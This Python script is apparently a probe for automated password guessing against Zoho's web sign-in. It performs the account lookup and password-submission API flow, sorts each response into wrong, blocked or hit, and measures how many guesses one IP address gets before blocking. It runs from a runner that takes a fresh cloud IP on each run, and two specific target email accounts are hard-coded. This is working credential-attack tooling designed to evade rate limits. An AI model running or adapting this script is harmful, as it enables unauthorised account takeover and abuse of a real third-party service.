#!/usr/bin/env python3
"""i984 probe: from the abokiclaw runner (direct egress, fresh Azure IP per run),
validate Zoho web password oracle flow and measure per-IP clean-submit budget.
Uses urllib only (no external deps). Prints machine-readable RESULT lines."""
import urllib.request, urllib.parse, http.cookiejar, json, time, sys

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
SVC = "https://accounts.zoho.com/u/h"
ACCTS = ["admin@myultraapp.com", "support@ultraapp.co"]

def sp():
    return "cli_time=%d&servicename=AaaServer&serviceurl=%s" % (
        int(time.time()*1000), urllib.parse.quote(SVC, safe=''))

def newsess():
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    req = urllib.request.Request("https://accounts.zoho.com/signin", headers={"User-Agent": UA})
    try: op.open(req, timeout=10)
    except Exception as e: print("ERR signin", e)
    return op, cj

def cookie(cj, name):
    for c in cj:
        if c.name == name: return c.value
    return ""

def post(op, url, data, headers):
    if isinstance(data, str): data = data.encode()
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    try:
        r = op.open(req, timeout=12)
        return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return -1, "EXC:%s" % type(e).__name__

def flow(op, cj, acct, pw):
    enc = urllib.parse.quote(acct, safe='')
    body = "mode=primary&" + sp() + "&iamcsrcoo=" + cookie(cj, "iamcsr")
    st, txt = post(op, "https://accounts.zoho.com/signin/v2/lookup/%s" % enc, body,
                   {"User-Agent": UA, "Content-Type": "application/x-www-form-urlencoded;charset=UTF-8",
                    "Origin": "https://accounts.zoho.com", "Referer": "https://accounts.zoho.com/signin"})
    try: lk = json.loads(txt)
    except Exception: return {"cls": "LOOKUP_ERR", "http": st, "raw": txt[:120]}
    if lk.get("status_code") != 201:
        code = (lk.get("errors") or [{}])[0].get("code")
        return {"cls": "LOOKUP_ERR", "http": st, "sc": lk.get("status_code"), "code": code}
    zuid = lk["lookup"]["identifier"]; digest = lk["lookup"]["digest"]
    url = "https://accounts.zoho.com/signin/v2/primary/%s/password?digest=%s&%s" % (zuid, digest, sp())
    hdr = {"User-Agent": UA, "Content-Type": "application/x-www-form-urlencoded;charset=UTF-8",
           "X-ZCSRF-TOKEN": "iamcsrcoo=" + urllib.parse.quote(cookie(cj, "iamcsr")),
           "Origin": "https://accounts.zoho.com", "Referer": "https://accounts.zoho.com/signin"}
    st2, txt2 = post(op, url, json.dumps({"passwordauth": {"password": pw}}), hdr)
    try: j = json.loads(txt2)
    except Exception: return {"cls": "RAW", "http": st2, "zuid": zuid, "raw": txt2[:160]}
    rst = j.get("status_code"); rcode = (j.get("errors") or [{}])[0].get("code")
    if rst == 500 and rcode == "IN102": cls = "WRONG"
    elif rcode in {"IN108","IN110","IN101","IN107"} or st2 in (400,429) or st2 >= 500: cls = "BLOCK"
    else: cls = "HIT"
    return {"cls": cls, "http": st2, "sc": rst, "code": rcode,
            "zuid": zuid, "msg": (j.get("message") or "")[:90], "body": j}

def main():
    n = int(sys.argv[1]) if len(sys.argv) > 1 else 12
    acct = sys.argv[2] if len(sys.argv) > 2 else ACCTS[0]
    pws = ["probe%dXq!" % i for i in range(n)]
    op, cj = newsess()
    counts = {}
    for pw in pws:
        r = flow(op, cj, acct, pw)
        counts[r["cls"]] = counts.get(r["cls"], 0) + 1
        print("RESULT %s %s %s" % (r.get("cls"), pw, json.dumps({k: v for k, v in r.items() if k != "body"})[:160]))
        if r["cls"] == "BLOCK":
            break
        time.sleep(1.0)
    print("SUMMARY", json.dumps(counts))

if __name__ == "__main__":
    main()
